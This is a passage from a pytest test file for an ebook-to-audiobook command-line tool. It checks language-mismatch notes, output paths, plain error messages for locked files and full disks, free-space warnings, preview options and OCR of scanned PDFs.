    monkeypatch.setattr("sys.stdin.isatty", lambda: False)

    assert cli.main(["convert", str(book)]) == 1

    captured = capsys.readouterr()
    assert (
        "tomecast: error: this book is mostly Chinese characters (Han), but the voice af_heart "
        "reads American English, so it can't read the words: they'd come out as letter names or "
        "noise. The Mandarin Chinese voices read it (see `tomecast voices`).\n"
    ) in captured.err
    assert "Kokoro voice model" not in captured.out  # no download offered for it
    assert FakeKokoro.made == []
    assert not book.with_suffix(".m4b").exists()


def test_a_voice_that_reads_the_book_voices_every_character(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = tmp_path / "lunyu.txt"
    book.write_text(_ANALECTS, encoding="utf-8")

    assert cli.main(["convert", str(book), "--voice", "zf_xiaobei"]) == 0

    out = capsys.readouterr().out
    assert (  # this TXT book doesn't say its language
        "Note: This book doesn't say what language it's in, so its numbers and dates are read "
        "as English, but the voice zf_xiaobei reads Mandarin Chinese. If the book is in "
        "Chinese, add --language zh.\n"
    ) in out
    spoken = "".join("".join(text.split()) for text in FakeKokoro.texts)
    assert "".join(_ANALECTS.split()) in spoken

    book.with_suffix(".m4b").unlink()
    assert cli.main(["convert", str(book), "--voice", "zf_xiaobei", "--language", "zh"]) == 0
    captured = capsys.readouterr()
    assert "--language" not in captured.out + captured.err


def test_text_the_voice_cant_read_gets_a_note_and_is_still_voiced(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    quote = "ἐπὶ οἴνοπα πόντον"
    voiced = "επι οινοπα πόντον"  # the English rules make polytonic Greek plain (marks.folded)
    book = build_epub(
        tmp_path / "sea.epub",
        [Page("one.xhtml", f"<h1>The Sea</h1><p>As Homer wrote, {quote}, it was dark.</p>")],
        toc=[NavPoint("The Sea", "one.xhtml")],
    )

    assert cli.main(["convert", str(book)]) == 0

    assert (
        "Note: Chapter 1, “The Sea”, has Greek text that the voice af_heart can't read, so it "
        f"will come out as letter names or noise: “{voiced}”.\n"
    ) in capsys.readouterr().err
    assert any(voiced in text for text in FakeKokoro.texts)


def _txt(tmp_path: Path, text: str = "It cost $5 on 4 July 1776.\n") -> Path:
    book = tmp_path / "story.txt"
    book.write_text(text, encoding="utf-8")
    return book


def test_language_picks_the_number_rules_and_says_when_the_voice_differs(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _txt(tmp_path)

    assert cli.main(["convert", str(book), "--language", "fr"]) == 0

    assert "It cost $5 on 4 July 1776." in FakeKokoro.texts  # as written: no English rules
    assert (
        "Note: This book's language is French (fr), but the voice af_heart reads American "
        "English, so it will read the French words with English sounds, and number and date "
        "rules are English only. See `tomecast voices` for the French voices; use --language "
        "if the book's language is wrong.\n"
    ) in capsys.readouterr().out


def test_a_book_in_another_language_gets_one_note_about_it(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Routing's note and the language check's are one note, not two about the same thing."""
    book = build_epub(
        tmp_path / "miserables.epub",
        [Page("one.xhtml", "<h1>Livre premier</h1><p>En 1815, M. Myriel était évêque.</p>")],
        toc=[NavPoint("Livre premier", "one.xhtml")],
        language="fr",
    )

    assert cli.main(["convert", str(book)]) == 0

    captured = capsys.readouterr()
    notes = [line for line in (captured.out + captured.err).splitlines() if "French" in line]
    assert notes == [
        "Note: This book's language is French (fr), but the voice af_heart reads American "
        "English, so it will read the French words with English sounds, and number and date "
        "rules are English only. See `tomecast voices` for the French voices; use --language "
        "if the book's language is wrong."
    ]
    assert "larger voice file" not in captured.out


@pytest.mark.parametrize("language", ["English", "eng", "und", " en"])
def test_a_book_in_english_however_it_says_so_gets_no_language_note(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], language: str
) -> None:
    book = build_epub(
        tmp_path / "story.epub",
        [Page("one.xhtml", "<h1>One</h1><p>It cost $5 on 4 July 1776.</p>")],
        toc=[NavPoint("One", "one.xhtml")],
        language=language,
    )

    assert cli.main(["convert", str(book)]) == 0

    assert "It cost five dollars on the fourth of July, seventeen seventy-six." in (
        FakeKokoro.texts
    )
    captured = capsys.readouterr()
    assert "voice speaks" not in captured.out + captured.err
    assert "language" not in captured.out + captured.err


@pytest.mark.parametrize("language", ["eng", "English", "en-GB"])
def test_language_takes_any_spelling_of_english(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], language: str
) -> None:
    assert cli.main(["convert", str(_txt(tmp_path)), "--language", language]) == 0

    assert "It cost five dollars on the fourth of July, seventeen seventy-six." in (
        FakeKokoro.texts
    )
    captured = capsys.readouterr()
    assert "--language" not in captured.out + captured.err


def test_a_voice_in_another_language_suggests_language(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _txt(tmp_path, "Il était une fois une petite fille.\n")

    assert cli.main(["convert", str(book), "--voice", "ff_siwis"]) == 0
    assert "If the book is in French, add --language fr." in capsys.readouterr().out

    book.with_suffix(".m4b").unlink()
    assert cli.main(["convert", str(book), "--voice", "ff_siwis", "--language", "French"]) == 0
    captured = capsys.readouterr()
    assert "--language" not in captured.out + captured.err


@pytest.mark.parametrize("command", [["convert", "book.epub"], ["preview", "Hello"]])
@pytest.mark.parametrize("language", ["und", "zzzz", "日本語", "-"])
def test_a_language_that_isnt_a_code_is_refused(
    capsys: pytest.CaptureFixture[str], command: list[str], language: str
) -> None:
    with pytest.raises(SystemExit) as exit_info:
        cli.main([*command, "--language", language])
    assert exit_info.value.code == 2
    assert "isn't a language code, like en, fr or zh" in capsys.readouterr().err


# --- Where the audiobook goes, and plain messages for files -----------------------------------


@pytest.mark.parametrize("slash", ["", "/"])
def test_an_output_folder_gets_the_book_named_inside_it(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], slash: str
) -> None:
    book = _epub(tmp_path)
    folder = tmp_path / "Audiobooks"
    folder.mkdir()

    assert cli.main(["convert", str(book), "-o", f"{folder}{slash}"]) == 0

    assert [p.name for p in folder.iterdir()] == ["story.m4b"]
    assert f"Done: {folder / 'story.m4b'}" in capsys.readouterr().out
    assert cli.main(["convert", str(book), "-o", f"{folder}{slash}"]) == 1
    assert "story.m4b already exists (use --force" in capsys.readouterr().err


def test_an_mp3_folder_can_end_in_a_slash(tmp_path: Path) -> None:
    book = _epub(tmp_path)

    assert cli.main(["convert", str(book), "--format", "mp3", "-o", f"{tmp_path}/chapters/"]) == 0

    assert len(list((tmp_path / "chapters").glob("*.mp3"))) == 2


@pytest.mark.parametrize("command", ["convert", "names"])
def test_a_folder_given_as_the_book_is_named_as_a_folder(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], command: str
) -> None:
    folder = tmp_path / "story.epub"
    folder.mkdir()

    assert cli.main([command, str(folder)]) == 1

    assert f"tomecast: error: {folder} is a folder, not a book file\n" in capsys.readouterr().err


def _locked(path: Path) -> PermissionError:
    return PermissionError(errno.EACCES, "Permission denied", str(path))


@pytest.mark.parametrize("command", ["convert", "names"])
def test_a_book_that_cant_be_opened_gets_a_plain_message(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    command: str,
) -> None:
    book = _epub(tmp_path)

    def locked(path: Path) -> NoReturn:
        raise _locked(path)

    monkeypatch.setattr(cli, "read_book", locked)

    assert cli.main([command, str(book)]) == 1

    err = capsys.readouterr().err
    assert "tomecast: error: couldn't open story.epub: permission denied\n" in err


@pytest.mark.parametrize(
    ("error", "message"),
    [
        (PermissionError(errno.EACCES, "Permission denied"),
         "couldn't write to {data} (Tomecast's data folder): permission denied"),
        (OSError(errno.ENOSPC, "No space left on device"),
         "the disk holding {data} is full: free some space, then run the same command again"),
    ],
)  # fmt: skip
def test_a_data_folder_that_cant_be_written_gets_a_plain_message(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    error: OSError,
    message: str,
) -> None:
    def unwritable(*args: object, **kwargs: object) -> NoReturn:
        raise error

    monkeypatch.setattr(cli, "work_folder", unwritable)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    err = capsys.readouterr().err
    assert f"tomecast: error: {message.format(data=tmp_path / 'data')}\n" in err
    assert "Errno" not in err
    assert FakeKokoro.voiced == 0


# --- A disk that fills up ---------------------------------------------------------------------

# What ffmpeg printed when the audiobook's folder filled up as it wrote it (a 1 MB tmpfs).
FFMPEG_DISK_FULL_LOG = (
    "[aost#0:0/aac @ 0x55ba234d9b40] Error submitting a packet to the muxer: No space left "
    "on device\n    Last message repeated 1 times\n"
    "[out#0/ipod @ 0x55ba234dcf40] Error muxing a packet\n"
    "[out#0/ipod @ 0x55ba234dcf40] Task finished with error code: -28 (No space left on device)\n"
    "[out#0/ipod @ 0x55ba234dcf40] Terminating thread with return code -28 (No space left on "
    "device)\n"
    "[out#0/ipod @ 0x55ba234dcf40] Error writing trailer: No space left on device\n"
    "[out#0/ipod @ 0x55ba234dcf40] Error closing file: No space left on device"
)
FULL = "the disk holding {folder} is full: free some space, then run the same command again"
SAVED = " to continue (the audio made so far is saved)"
OTHER_DISK = ". Or use -o to save the audiobook somewhere else"


def _no_room_after(
    monkeypatch: pytest.MonkeyPatch, pieces: int, error: int = errno.ENOSPC, *, named: bool
) -> list[bool]:
    """The disk fills up once ``pieces`` are voiced: the next piece fails as open() does (the
    file ``named``) or as write() does (no file named). Clear the list to make room again."""
    full = [True]
    synthesize = FakeKokoro.synthesize

    def write(self: FakeKokoro, text: str, output: Path) -> None:
        if full and FakeKokoro.voiced >= pieces:
            raise OSError(error, os.strerror(error), *((str(output),) if named else ()))
        synthesize(self, text, output)

    monkeypatch.setattr(FakeKokoro, "synthesize", write)
    return full


def _assert_plain(err: str) -> None:
    """No error numbers, ffmpeg log lines or "run it again" without freeing space first."""
    assert "Errno" not in err
    assert "No space left" not in err and "0x" not in err
    assert "Run the same command again" not in err
    assert "Traceback" not in err


@pytest.mark.parametrize(
    ("error", "named"),
    [(errno.ENOSPC, False), (errno.ENOSPC, True), (getattr(errno, "EDQUOT", errno.ENOSPC), False)],
    ids=["write", "open", "quota"],
)
def test_a_disk_that_fills_up_while_voicing_says_so_plainly(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    error: int,
    named: bool,
) -> None:
    """Not "[Errno 28] No space left on device" and "Run the same command again to continue",
    which only fails the same way until there's room."""
    book = _epub(tmp_path)
    full = _no_room_after(monkeypatch, 2, error, named=named)

    assert cli.main(["convert", str(book)]) == 1

    err = capsys.readouterr().err
    data = tmp_path / "data"
    assert f"tomecast: error: {FULL.format(folder=data)}{SAVED}\n" in err
    _assert_plain(err)
    assert not (tmp_path / "story.m4b").exists()

    full.clear()  # room again: the same command picks up where it stopped
    assert cli.main(["convert", str(book)]) == 0
    assert "Picked up where the last run stopped (2 pieces)" in capsys.readouterr().out


def test_a_disk_full_before_the_first_piece_doesnt_say_audio_was_saved(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    _no_room_after(monkeypatch, 0, named=False)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    err = capsys.readouterr().err
    assert f"tomecast: error: {FULL.format(folder=tmp_path / 'data')}\n" in err
    _assert_plain(err)


@pytest.mark.parametrize("output_format", ["m4b", "mp3"])
def test_a_disk_that_fills_up_while_packaging_says_so_plainly(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    output_format: str,
) -> None:
    """ffmpeg writes only the audiobook, so its "No space left on device" is the audiobook's
    folder's disk: free some space there, or save it on another disk."""

    def full(*args: object, **kwargs: object) -> NoReturn:
        raise packaging.PackagingError(
            f"ffmpeg failed (exit code 228). Its last lines of output:\n{FFMPEG_DISK_FULL_LOG}",
            exit_code=228,
            log_tail=FFMPEG_DISK_FULL_LOG,
        )

    packager = "write_m4b" if output_format == "m4b" else "write_mp3s"
    monkeypatch.setattr(f"tomecast.convert.{packager}", full)
    book = _epub(tmp_path)

    assert cli.main(["convert", str(book), "--format", output_format]) == 1

    err = capsys.readouterr().err
    assert f"tomecast: error: {FULL.format(folder=tmp_path)}{SAVED}{OTHER_DISK}\n" in err
    _assert_plain(err)
    assert "ffmpeg" not in err


def test_a_full_data_disk_while_packaging_names_the_data_folder(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Packaging's own scratch files (the chapter list, the cover) go in the work folder."""

    def full(*args: object, **kwargs: object) -> NoReturn:
        raise OSError(errno.ENOSPC, os.strerror(errno.ENOSPC))

    monkeypatch.setattr("tomecast.convert.write_m4b", full)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    err = capsys.readouterr().err
    assert f"tomecast: error: {FULL.format(folder=tmp_path / 'data')}{SAVED}\n" in err
    _assert_plain(err)


def test_other_failures_while_packaging_keep_their_message(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def broken(*args: object, **kwargs: object) -> NoReturn:
        raise packaging.PackagingError("the cover isn't a JPEG or PNG image")

    monkeypatch.setattr("tomecast.convert.write_m4b", broken)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    err = capsys.readouterr().err
    assert (
        "tomecast: error: the cover isn't a JPEG or PNG image\n"
        "The audio made so far is saved. Run the same command again to continue.\n"
    ) in err


def test_a_full_disk_is_found_under_other_errors_and_named_by_its_file(tmp_path: Path) -> None:
    data, books = tmp_path / "data", tmp_path / "books"

    def no_space(*filename: str) -> OSError:
        return OSError(errno.ENOSPC, os.strerror(errno.ENOSPC), *filename)

    try:
        try:
            raise no_space(str(books / ".story.1234abcd.partial.m4b"))
        except OSError as cause:
            raise EngineError("the voice engine stopped") from cause
    except EngineError as error:
        assert cli._full_disk(error, data, books) == str(books)
    assert cli._full_disk(no_space(str(data / "cache" / "x.wav")), data, tmp_path) == str(data)
    elsewhere = tmp_path / "elsewhere"
    assert cli._full_disk(no_space(str(elsewhere / "x.wav")), data, books) == str(elsewhere)
    assert cli._full_disk(no_space(), data, books) == str(data)  # the pieces go there
    assert cli._full_disk(EngineError("the voice engine stopped"), data, books) is None
    assert cli._full_disk(OSError(errno.EIO, "Input/output error"), data, books) is None
    ffmpeg_failed = packaging.PackagingError("ffmpeg failed", exit_code=1, log_tail="Bad cover")
    assert cli._full_disk(ffmpeg_failed, data, books) is None


def _full_data_disk(root: Path) -> Callable[..., NoReturn]:
    def full(*args: object, **kwargs: object) -> NoReturn:
        raise OSError(errno.ENOSPC, os.strerror(errno.ENOSPC), str(root / ".installed.json.x"))

    return full


@pytest.mark.parametrize(
    "step",
    ["tomecast.cli.forget_failures", "tomecast.voices.prepare_voice", "tomecast.cli.probe"],
    ids=["forget", "prepare", "probe"],
)
def test_scan_on_a_full_disk_says_so_without_a_traceback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str], step: str
) -> None:
    root = tmp_path / "data"
    monkeypatch.setattr(step, _full_data_disk(root))

    assert cli.main(["scan", "--yes"]) == 1

    err = capsys.readouterr().err
    assert f"tomecast: error: {FULL.format(folder=root)}\n" in err
    _assert_plain(err)


def test_scan_on_a_data_folder_it_cant_write_says_so(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    root = tmp_path / "data"

    def locked(*args: object, **kwargs: object) -> NoReturn:
        raise _locked(root / "installed.json")

    monkeypatch.setattr(cli, "forget_failures", locked)

    assert cli.main(["scan"]) == 1

    err = capsys.readouterr().err
    assert (
        f"tomecast: error: couldn't write to {root} (Tomecast's data folder): permission denied\n"
    ) in err


def test_preview_on_a_full_data_disk_says_so_without_a_traceback(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    played: list[Path],
) -> None:
    monkeypatch.setattr("tomecast.voices.prepare_voice", _full_data_disk(tmp_path / "data"))

    assert cli.main(["preview", "Galadriel"]) == 1

    err = capsys.readouterr().err
    assert f"tomecast: error: {FULL.format(folder=tmp_path / 'data')}\n" in err
    _assert_plain(err)
    assert played == []


def test_preview_on_a_full_temporary_folder_says_so(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str], played: list[Path]
) -> None:
    _no_room_after(monkeypatch, 0, named=False)

    assert cli.main(["preview", "Galadriel"]) == 1

    err = capsys.readouterr().err
    assert f"tomecast: error: {FULL.format(folder=Path(tempfile.gettempdir()))}\n" in err
    _assert_plain(err)


# --- Room for the book, said before voicing ---------------------------------------------------


def _free_space(monkeypatch: pytest.MonkeyPatch, free: Callable[[Path], int]) -> None:
    """``shutil.disk_usage`` says ``free(path)`` bytes are free (it's the same module in cli)."""
    usage = shutil.disk_usage(Path.cwd())
    monkeypatch.setattr(shutil, "disk_usage", lambda path: usage._replace(free=free(path)))


def test_a_disk_without_room_for_the_book_gets_a_note_and_the_run_goes_on(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    _free_space(monkeypatch, lambda path: 0)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    note = (
        f"Note: Tomecast needs about 1 MB free in {tmp_path / 'data'} and {tmp_path} for the "
        "voiced pieces and the audiobook, and that disk has 0 MB free. Free some space, or the "
        "run will stop when the disk is full.\n"
    )
    assert note in out
    assert out.index(note) < out.index("Using the CPU")  # before the engine starts
    assert (tmp_path / "story.m4b").is_file()  # only a note: the estimate can be wrong


@pytest.mark.parametrize("short", ["data", "output"])
def test_each_disk_gets_its_own_note(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    short: str,
) -> None:
    """The data folder and the audiobook on two disks: only the one without room is named."""
    data = tmp_path / "data"
    monkeypatch.setattr(cli, "_disk_of", lambda path: 1 if path.is_relative_to(data) else 2)
    _free_space(
        monkeypatch,
        lambda path: 0 if Path(path).is_relative_to(data) == (short == "data") else 10**12,
    )

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    if short == "data":
        assert (
            f"Note: Tomecast needs about 1 MB free in {data} for the voiced pieces, and that "
            "disk has 0 MB free. Free some space, or the run will stop when the disk is full.\n"
        ) in out
    else:
        assert (
            f"Note: Tomecast needs about 1 MB free in {tmp_path} for the audiobook, and that "
            "disk has 0 MB free. Free some space, or use -o to save the audiobook somewhere "
            "else.\n"
        ) in out
    assert out.count("Note: Tomecast needs") == 1


def test_no_space_note_when_there_is_room_or_the_disk_cant_say(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _epub(tmp_path)
    _free_space(monkeypatch, lambda path: 10**12)
    assert cli.main(["convert", str(book), "-o", str(tmp_path / "one.m4b")]) == 0
    assert "Note: Tomecast needs" not in capsys.readouterr().out

    def unknown(path: Path) -> NoReturn:
        raise PermissionError(errno.EACCES, "Permission denied", str(path))

    monkeypatch.setattr(shutil, "disk_usage", unknown)
    assert cli.main(["convert", str(book), "-o", str(tmp_path / "two.m4b")]) == 0
    assert "Note: Tomecast needs" not in capsys.readouterr().out


def test_pieces_already_voiced_need_no_more_room(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A run that picks up where one stopped needs room only for what's left."""
    book = _epub(tmp_path)
    failed: list[bool] = []

    def once(*args: object, **kwargs: object) -> object:
        if not failed:
            failed.append(True)
            raise packaging.PackagingError("the cover isn't a JPEG or PNG image")
        return packaging.write_m4b(*args, **kwargs)  # type: ignore[arg-type]

    monkeypatch.setattr("tomecast.convert.write_m4b", once)
    assert cli.main(["convert", str(book)]) == 1  # every piece voiced, then it stopped
    voiced = sum(wav.stat().st_size for wav in tmp_path.glob("data/cache/*/chunks/*.wav"))
    # The estimate for the pieces is exactly what was voiced.
    monkeypatch.setattr(cli, "pieces_bytes", lambda *args, **kwargs: voiced / cli._SPACE_MARGIN)
    _free_space(monkeypatch, lambda path: 0)
    capsys.readouterr()

    assert cli.main(["convert", str(book)]) == 0

    out = capsys.readouterr().out
    assert f"Note: Tomecast needs about 1 MB free in {tmp_path} for the audiobook," in out
    assert "voiced pieces" not in out


def test_preview_refuses_a_folder_or_a_name_that_isnt_wav(
    tmp_path: Path, played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["preview", "Galadriel", "-o", str(tmp_path)]) == 1
    assert (
        f"tomecast: error: {tmp_path} is a folder: give the preview a file name ending in .wav\n"
    ) in capsys.readouterr().err

    mp3 = tmp_path / "hello.mp3"
    assert cli.main(["preview", "Galadriel", "-o", str(mp3)]) == 1
    assert (
        f"tomecast: error: {mp3} doesn't end in .wav: the preview is a WAV file, so give it a "
        "name like hello.wav\n"
    ) in capsys.readouterr().err
    assert not mp3.exists()
    assert FakeKokoro.texts == []

    assert cli.main(["preview", "Galadriel", "-o", str(tmp_path / "HELLO.WAV")]) == 0


def test_preview_says_when_the_file_cant_be_written(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    out = tmp_path / "word.wav"

    def locked(source: Path, target: Path) -> NoReturn:
        raise _locked(target)

    monkeypatch.setattr("tomecast.cli.shutil.copyfile", locked)

    assert cli.main(["preview", "Galadriel", "-o", str(out)]) == 1
    err = capsys.readouterr().err
    assert f"tomecast: error: couldn't write to {out}: permission denied\n" in err


def test_preview_refuses_a_book_that_doesnt_exist(
    tmp_path: Path, played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    missing = tmp_path / "stroy.epub"
    assert cli.main(["preview", "Zorp", "--book", str(missing)]) == 1
    assert f"tomecast: error: {missing} doesn't exist\n" in capsys.readouterr().err
    assert FakeKokoro.texts == []


def _french_epub(tmp_path: Path) -> Path:
    return build_epub(
        tmp_path / "conte.epub",
        [Page("one.xhtml", "<h1>Un</h1><p>Il était une fois.</p>")],
        language="fr",
    )


def test_preview_uses_the_books_language_rules(tmp_path: Path, played: list[Path]) -> None:
    book = _french_epub(tmp_path)

    assert cli.main(["preview", "Dr. Smith paid $5.", "--book", str(book)]) == 0
    assert FakeKokoro.texts[-1] == "Dr. Smith paid $5."  # as written, like the book will be

    assert cli.main(["preview", "Dr. Smith paid $5.", "--book", str(book), "--language", "en"]) == 0
    assert FakeKokoro.texts[-1] == "Doctor Smith paid five dollars."

    assert cli.main(["preview", "Dr. Smith paid $5.", "--language", "fr"]) == 0
    assert FakeKokoro.texts[-1] == "Dr. Smith paid $5."


def test_preview_with_a_book_it_cant_read_uses_english_and_says_so(
    tmp_path: Path, played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    book = tmp_path / "broken.epub"
    book.write_bytes(b"not a zip")

    assert cli.main(["preview", "Dr. Smith paid $5.", "--book", str(book)]) == 0

    assert FakeKokoro.texts == ["Doctor Smith paid five dollars."]
    err = capsys.readouterr().err
    assert "Note: couldn't read broken.epub (" in err
    assert "), so the English rules are used.\n" in err


# --- Scanned PDFs (--ocr) ---------------------------------------------------------------------

SCANNED = [
    "One dollar and eighty-seven cents. That was all.",
    "Three times Della counted it. And the next day would be Christmas.",
    "There was clearly nothing to do but flop down on the shabby little couch and howl.",
]


def _scan_pdf(tmp_path: Path, text_pages: Sequence[str] = ()) -> Path:
    """Three scanned pages (pictures, with no text), after ``text_pages``."""
    pages = [PageBuilder().paragraph([text]).page for text in text_pages]
    pages += [PageBuilder().picture(0, 0, PAGE_WIDTH, PAGE_HEIGHT).page for _ in range(3)]
    return build_pdf(tmp_path / "scan.pdf", pages, title="A Scan")


def _eight_threads(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    """A 16-thread machine with memory to spare, plugged in: the CPU reads with 8 threads, so
    the time estimates are the same on every machine the tests run on."""
    monkeypatch.setattr(machine, "cpu_count", lambda: 16)
    pin_machine(monkeypatch, tmp_path / "machine")


def test_a_scan_is_refused_with_how_to_read_it_with_ocr(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    _eight_threads(monkeypatch, tmp_path)

    assert cli.main(["convert", str(_scan_pdf(tmp_path))]) == 1

    error = capsys.readouterr().err
    assert "scan.pdf is a scan: its pages are pictures" in error
    size = sum(asset.size for asset in (*manifest.OCR_ASSETS, manifest.LLAMACPP_CPU))
    assert (
        f"Run again with --ocr to read its 3 pages with OCR (about 1 min here, after a "
        f"{size / 1e9:.1f} GB download, once)." in error
    )
    assert "Traceback" not in error


def test_a_scan_with_a_text_stamp_is_refused_and_read_with_ocr(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A scan whose pages carry a small stamp of real text, as HathiTrust's and Google's do,
    isn't made into an audiobook of the stamp (pdf-PDF-14): it's refused as a scan, and with
    --ocr its pages are read and voiced, the stamp's text layer left out."""
    _eight_threads(monkeypatch, tmp_path)
    stamp = "Generated on 2026-12-14 15:32 GMT / Public Domain, Google-digitized"
    pages = []
    for _ in range(3):
        page = PageBuilder().picture(0, 40, PAGE_WIDTH, PAGE_HEIGHT - 40)
        pages.append(page.line(stamp, size=7, y=20, x=MARGIN).page)
    path = build_pdf(tmp_path / "stamped.pdf", pages, title="A Stamped Scan")

    assert cli.main(["convert", str(path)]) == 1
    error = capsys.readouterr().err
    assert "stamped.pdf is a scan: its pages are pictures" in error
    assert "Run again with --ocr to read its 3 pages with OCR" in error

    no_real_ocr(monkeypatch, FakeReader(SCANNED))
    FakeKokoro.texts = []
    assert cli.main(["convert", str(path), "--ocr"]) == 0
    assert " ".join(FakeKokoro.texts).split() == " ".join(SCANNED).split()


def test_ocr_asks_before_it_downloads_and_says_how_much(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(ocr, "layout_extra_missing", lambda: None)  # none on CI's Python 3.15
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 1

    captured = capsys.readouterr()
    assert "Tomecast needs to download these once:" in captured.out
    assert "MiniCPM-OCR 1.0 text reader (8-bit) (812 MB)" in captured.out
    assert "MiniCPM-OCR 1.0 vision part (16-bit) (901 MB)" in captured.out
    assert "Licences: MiniCPM-OCR and the Docling Heron layout model are Apache 2.0" in captured.out
    wanted = (*manifest.OCR_ASSETS, manifest.LLAMACPP_CPU)
    size = cli._megabytes(sum(asset.size for asset in wanted))
    on_disk = cli._megabytes(sum(asset.installed_size for asset in wanted))
    assert f"Total: {size} to download, about {on_disk} on disk, saved in " in captured.out
    assert "the OCR add-on needs downloading; run again with --yes" in captured.err
    assert not (tmp_path / "data" / "models").exists()  # nothing was downloaded


def test_ocr_is_refused_when_the_answer_is_no(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(ocr, "layout_extra_missing", lambda: None)  # none on CI's Python 3.15
    _at_a_terminal(monkeypatch)
    monkeypatch.setattr("builtins.input", lambda prompt="": "n")

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 1

    assert "nothing was downloaded, so the scanned pages can't be read" in capsys.readouterr().err


def test_convert_with_ocr_voices_every_word_of_the_scan_in_order(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    _eight_threads(monkeypatch, tmp_path)
    no_real_ocr(monkeypatch, FakeReader(SCANNED))
    path = _scan_pdf(tmp_path, ["The magi, as you know, were wise men."])

    assert cli.main(["convert", str(path), "--ocr"]) == 0

    out = capsys.readouterr().out
    assert "Reading 3 scanned pages with OCR: about 1 min here." in out
    assert "Reading the pages on the CPU" in out
    assert "Read 3 scanned pages in" in out
    assert (tmp_path / "scan.m4b").is_file()
    spoken = " ".join(FakeKokoro.texts)
    assert spoken.split() == " ".join(["The magi, as you know, were wise men.", *SCANNED]).split()


def test_the_page_line_updates_in_place_past_the_terminal_filter(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The page line clears the rest of the line with a real escape sequence, not one the
    filter for book text would print as ``\\x1b[K``."""
    no_real_ocr(monkeypatch, FakeReader(SCANNED))
    terminal = _Terminal()
    monkeypatch.setattr("sys.stderr", terminal)

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 0

    shown = terminal.getvalue()
    assert "\rReading page 1 of 3 · about " in shown
    assert "left\x1b[K" in shown
    assert "\\x1b" not in shown


def test_ocr_says_which_card_it_reads_on(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    no_real_ocr(monkeypatch, FakeReader(SCANNED), card="NVIDIA RTX PRO 1000")
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 0

    assert "Reading the pages on the graphics card: NVIDIA RTX PRO 1000." in capsys.readouterr().out


def test_ocr_says_why_it_reads_on_the_cpu_when_the_card_was_wanted_and_how_long_that_takes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The card didn't answer in time (a busy machine): the time first said was the card's,
    so the reason and the CPU's time follow, once (not again as a note at the end)."""
    _eight_threads(monkeypatch, tmp_path)
    no_real_ocr(monkeypatch, FakeReader(SCANNED), warning=llamacpp.CARD_NO_ANSWER_NOTE)
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)

    assert cli.main(["convert", str(_scan_pdf(tmp_path)), "--ocr"]) == 0

    out = capsys.readouterr().out
